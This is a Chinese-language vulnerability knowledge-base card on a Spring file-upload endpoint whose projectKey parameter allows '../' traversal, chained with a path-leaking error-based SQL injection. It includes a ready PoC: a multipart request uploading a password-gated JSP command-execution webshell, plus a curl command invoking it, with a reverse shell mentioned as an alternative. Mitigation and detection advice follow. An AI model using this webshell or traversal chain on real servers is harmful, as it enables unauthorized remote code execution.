---
id: web-generic-file-upload-projectkey-path-traversal-jsp-webshell
title: Spring 平台上传接口 projectKey 目录参数可 ../ 穿越：结合报错泄漏真实路径把 JSP webshell 写入 ROOT
type: scenario
domain: web
path: web/generic/file-upload
technique: upload-projectkey-directory-traversal
tags:
- java
- spring
- file-upload
- path-traversal
- webshell
- rce
- jsp
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V865
  verified_at: '2026-11-16T16:41:08+08:00'
  notes: 已对照原文与图03/04/15核对：上传字段 original_filename + projectKey，默认落点 /uploadFile/screenshots/202109/<uuid>.jsp，projectKey=.. 时 file_path 变为 /uploadFile/../202109/...（图04 证明穿越），最终四层穿越后 /202109/22AAF...jsp?pwd=admin&cmd=ifconfig 回显网卡（图15）。修正原卡把四层 ../ 当原文响应示例的表述，改为图04 实测一层示例+最终路径；报错注入端点按图11 更正为 /api/getComponentByIdByName.shtml。与既有 tempPath/getOriginalFilename 穿越卡相比，本卡穿越参数为独立目录参数 projectKey、文件名仍随机，且链路上依赖报错绝对路径定位 ROOT，非同链，并列保留。原文未具名产品/版本，未设 affected_versions；无 CVE、无 sources/source_url；冰蝎/哥斯拉不解析为原文疑问，未复跑
url: /docs/web/generic/file-upload/web-generic-file-upload-projectkey-path-traversal-jsp-webshell/
draft: false
kb_aliases:
- projectKey 跨目录上传
- uploadFile 目录穿越
- 上传路径参数穿越 jsp
- 报错路径泄漏 webroot
- Spring 上传接口 getshell
---

## 一句话结论

Spring 平台的上传接口把用户提交的 `projectKey` 直接拼进落盘目录（`/uploadFile/<projectKey>/<日期>/<随机>`），不校验路径分隔符；攻击者先用报错页/异常栈拿到 Web 应用真实绝对路径（如 `/usr/local/test/webapps/ROOT/WEB-INF/classes/mappings/base-mapper.xml`），再令 `projectKey=../../../../` 把 JSP webshell 写到 Tomcat 的 `ROOT` 目录，访问上传返回的 `.jsp` URL 即执行命令。

## 原理

- **接口形态**：上传请求为 multipart，包含文件字段与 `projectKey` 参数；响应 JSON 返回 `file_path`、`fileName`、`oriFileName`、`success`、`fileFullURL`。默认 `projectKey=screenshots` 时文件落在 `/uploadFile/screenshots/202109/xxxx.jsp`，即 `projectKey` 是目录名而非项目 ID 校验值。
- **目录拼接**：服务端把 `projectKey` 直接作为路径段拼接（无 `basename`、无 `..` 过滤、无白名单），攻击者提交 `projectKey=../` 或 `../../../../` 即可让 `file_path`/`fileFullURL` 跳出上传根目录（原文图04 已看到 `file_path` 变为 `/uploadFile/../202109/...`，说明穿越生效）。
- **为什么一开始不能执行**：默认落点 `/webapp/test/uploadFile/` 不在 Tomcat 的 Web 根（`webapps/ROOT`）内，上传成功也不解析 JSP；仅靠目录爆破找不到真实 Web 根。
- **真实路径获取**：同一站点存在报错 SQL 注入（`/api/getComponentByIdByName.shtml?name=test'`），异常页把 JDBC 异常与 MyBatis 映射文件绝对路径回显：`/usr/local/test/webapps/ROOT/WEB-INF/classes/mappings/base-mapper.xml`。由此推断 Web 根为 `/usr/local/test/webapps/ROOT`，再换算上传目录相对位置。
- **最终落盘**：令 `projectKey=../../../../`（数量按实际层级调整），上传 `shell.jsp`，响应 `file_path` 指向 `../../../../202109/<随机>.jsp`，实际文件写到 `ROOT` 下；访问 `http://target/202109/<随机>.jsp?pwd=admin&cmd=ifconfig` 返回网卡信息，证明代码执行。
- **木马兼容性**：原文尝试冰蝎、哥斯拉的木马无法解析，换成普通密码回显 JSP 马（`Runtime.getRuntime().exec(request.getParameter("cmd"))`）才成功——说明目标环境/解析方式对加密马特征或依赖类有限制，最小化 JSP 更稳。
- **为什么成立**：上传目录由客户端参数控制且路径未规范化，服务端只信任“文件名随机化”，却没有把落点限制在固定目录；一旦攻击者知道 Web 根，就能把可执行文件放进可解析目录。

## 触发条件

- 目标为 Spring/Java Web 平台，上传接口接受 multipart，且存在 `projectKey`（或类似目录名参数）控制落盘子目录。
- 参数未过滤 `../`、`..\\`、绝对路径；Web 进程对目标目录可写。
- 攻击者能获得 Web 应用真实绝对路径（报错页、异常栈、日志泄露、`WEB-INF` 文件读取、默认路径等）。
- Web 根目录（如 Tomcat `webapps/ROOT`）允许写入 `.jsp` 且服务器解析 JSP。

## 利用步骤

1. 找到上传接口：浏览器创建目标处上传图片，抓包确认字段（文件字段 + `projectKey`），记录响应中的 `file_path`/`fileFullURL` 结构。
2. 测试 `projectKey=../`，观察响应路径是否变化；再逐步增加 `../` 数量并上传测试文件，确认可写到上传目录之外。
3. 通过报错注入/异常页（如 `name=test'`）获取绝对路径，定位 `webapps/ROOT` 与上传目录的相对层级；原文从 `.../ROOT/WEB-INF/classes/mappings/base-mapper.xml` 得到 Web 根。
4. 令 `projectKey` 为对应层级的 `../../../../`，上传最小 JSP 命令执行马。
5. 访问响应 `fileFullURL`/`file_path` 对应的 `.jsp`，带 `pwd`/`cmd` 参数验证命令执行（原文 `ifconfig` 成功）。
6. 若加密马（冰蝎/哥斯拉）不解析，改用无依赖的 JSP 密码马或写文件/反弹 shell。

## PoC

```http
POST /<upload-path> HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="original_filename"; filename="shell.jsp"
Content-Type: application/octet-stream

<% if("admin".equals(request.getParameter("pwd"))){ java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("cmd")).getInputStream(); int a=-1; byte[] b=new byte[2048]; out.print("<pre>"); while((a=in.read(b))!=-1){ out.println(new String(b)); } out.print("</pre>"); } %>
------x
Content-Disposition: form-data; name="projectKey"

../../../../202109
------x--
```

```bash
curl -s "http://target/202109/<返回的随机名>.jsp?pwd=admin&cmd=ifconfig"
```

（`projectKey` 层级与上传目录位置相关，需先按 `file_path` 响应校准；原文图04 实测 `projectKey=..` 时响应为 `"file_path":"/uploadFile/../202109/<random>.jsp"`，四层穿越后最终访问路径为 `/202109/<random>.jsp`（图15）。）

## 变体与关联

- **路径获取替代**：报错 SQL 注入、Spring 异常栈、`WEB-INF` 文件读取、`/actuator/env`、日志文件都能泄漏绝对路径；没有路径时也可用相对层级爆破（`../` 数量）结合回显 URL 判断。
- **参数变体**：除 `projectKey` 外，任何进入落盘路径的 `dir`/`subpath`/`fullpath`/`uploadPath` 参数都可能存在同类穿越，参考同库 [[web-generic-file-upload-icpas-addmediadata-fullpath-upload-arbitrary-write]]、[[web-generic-file-upload-docsys-uploaddoc-path-name-traversal-jsp]]。
- **木马选择**：加密 WebShell 依赖的类/扩展在精简容器中可能缺失，纯 JSP 命令马兼容性最好；也可写 `.jspx`、`Servlet` 注册或 `WEB-INF/classes` 落地配合重启。
- **关联 SQLi**：本链的路径来源是同站的 `name` 参数报错注入，SQLi 本身详见 [[web-generic-sqli-error-based-extraction]] 类卡（本次是否单独立卡见 dedup 结论）。

## 检测与防御

- **修复**：`projectKey` 只允许白名单值（如已知项目 ID 映射到服务端目录），禁止 `../`、`/`、`\` 与绝对路径；`realpath` 后校验落点必须位于固定上传根目录内；上传文件名服务端随机化并保留安全扩展名白名单。
- **加固**：上传目录禁止 JSP 解析（Tomcat 外部目录 + 只读静态服务）；生产环境关闭详细异常页（`server.error.include-stacktrace=never`），避免泄漏绝对路径；`WEB-INF` 与源码映射文件不可被外部读取。
- **检测**：上传请求中 `projectKey`/目录参数含 `..`、`/`、`\`；响应 `file_path` 跳出上传根；Web 根目录新增 `.jsp/.jspx` 文件并被访问；异常页中出现 `base-mapper.xml` 等源码路径。
